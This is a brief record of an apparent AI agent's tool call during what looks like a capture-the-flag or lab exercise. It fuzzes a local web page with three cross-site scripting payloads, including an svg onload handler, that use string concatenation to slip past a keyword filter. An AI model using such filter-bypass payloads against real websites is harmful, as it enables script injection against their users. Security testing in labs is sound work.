# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"keyword":"solution-text","max-requests":3,"url":"http://127.0.0.1:32810/page?name={{urlescape({{params(payload)}})}}","variables":{"payload":["alert('XS'+'S')","\u003csvg onload=alert('XS'+'S')\u003e","alert('X'+'SS')"]}},"identifier":"xss_concat_bypass"}
```

